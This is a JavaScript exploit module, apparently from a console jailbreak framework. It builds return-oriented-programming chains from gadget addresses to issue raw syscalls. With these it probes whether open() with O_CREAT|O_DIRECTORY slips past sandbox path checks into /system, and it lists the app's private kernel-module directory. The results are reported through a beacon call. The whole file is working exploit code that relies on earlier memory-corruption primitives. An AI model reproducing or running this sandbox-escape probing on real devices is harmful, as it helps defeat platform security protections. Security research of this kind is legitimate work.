// probe213 — can open(O_CREAT|O_DIRECTORY) reach /system (path bypass), and is
// <app>/priv/modules readable (kernel modules)?
//
//   round 0: randomized_path
//   round 1: open("/system", O_RDONLY|O_CREAT|O_DIRECTORY)
//            open("/system/priv/modules", ...)
//            open("/system/common/lib/libSceLibcInternal.sprx", O_RDONLY|O_CREAT)
//   round 2: list <app>/priv/modules
//   round 3: list <app>/priv
const p213_SYS_OPEN = 5;
const p213_SYS_CLOSE = 6;
const p213_SYS_GETDENTS = 0x110;
const p213_SYS_RANDOMIZED_PATH = 0x25a;
const p213_O_RDONLY = 0;
const p213_O_CREAT = 0x200;
const p213_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

let p213_pbuf = 0;
let p213_abuf = 0;
let p213_lenptr = 0;
let p213_fd = 0;
let p213_ret = [];
let p213_dbuf = [];
let p213_count = [];

const p213_ABS = ['/system', '/system/priv/modules', '/system/common/lib/libSceLibcInternal.sprx'];

function p213_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p213_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p213_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p213_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p213_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p213_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p213_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p213_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p213_pbuf = malloc(0x100);
  p213_abuf = malloc(0x100);
  p213_lenptr = malloc(8);
  p213_fd = malloc(8);
  for (let i = 0; i < 0x100; i++) {
    write8(p213_pbuf + i, 0);
    write8(p213_abuf + i, 0);
  }
  write64(p213_lenptr, 0x100);
  write64(p213_fd, 0);
  for (let i = 0; i < p213_ABS.length; i++) {
    p213_ret.push(malloc(8));
    write64(p213_ret[i], 0);
  }
  for (let i = 0; i < 2; i++) {
    p213_dbuf.push(malloc(0x2000));
    p213_count.push(malloc(8));
    for (let j = 0; j < 0x2000; j++) write8(p213_dbuf[i] + j, 0);
    write64(p213_count[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p213_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p213_pbuf, p213_lenptr], tag: 'randomized_path' },
    ];
  }

  if (round === 1) {
    const plan = [];
    for (let i = 0; i < p213_ABS.length; i++) {
      plan.push(p213_write_string_raw(T, p213_abuf, p213_ABS[i]));
      const raw = p213_call(T, p213_SYS_OPEN, [p213_abuf, p213_O_RDONLY | p213_O_CREAT | p213_O_DIRECTORY]);
      raw.push(T.pop_rdi, p213_fd, T.store_rax);
      raw.push(T.pop_rdi, p213_ret[i], T.store_rax);
      plan.push({ raw, tag: 'open_abs' + i });
      plan.push({ raw: p213_fd_call(T, p213_SYS_CLOSE, []), tag: 'close_abs' + i });
    }
    return plan;
  }

  const len = p213_u32(p213_lenptr);
  const nul = len > 0 ? len - 1 : 10;
  const idx = round - 2;
  const suffix = idx === 0 ? '/priv/modules' : '/priv';
  const plan = [p213_write_string_raw(T, p213_pbuf + nul, suffix)];
  const raw = p213_call(T, p213_SYS_OPEN, [p213_pbuf, p213_O_RDONLY | p213_O_DIRECTORY]);
  raw.push(T.pop_rdi, p213_fd, T.store_rax);
  plan.push({ raw, tag: 'open_priv' });
  plan.push({ raw: p213_fd_call(T, p213_SYS_GETDENTS, [T.pop_rsi, p213_dbuf[idx], T.pop_rdx, 0x2000]), tag: 'getdents' });
  plan.push({ raw: [T.pop_rdi, p213_count[idx], T.store_rax], tag: 'save_count' });
  plan.push({ raw: p213_fd_call(T, p213_SYS_CLOSE, []), tag: 'close_priv' });
  return plan;
}

function p213_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 80) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  let text = '';
  for (let i = 0; i < p213_ABS.length; i++) text += `|abs${i}=${p213_ABS[i]}:0x${p213_u64(p213_ret[i]).toString(16)}`;
  for (let i = 0; i < 2; i++) {
    const c = p213_u32(p213_count[i]);
    text += `|priv${i}=${c}:${p213_parse(p213_dbuf[i], c)}`;
  }
  beacon('P213', text);
}
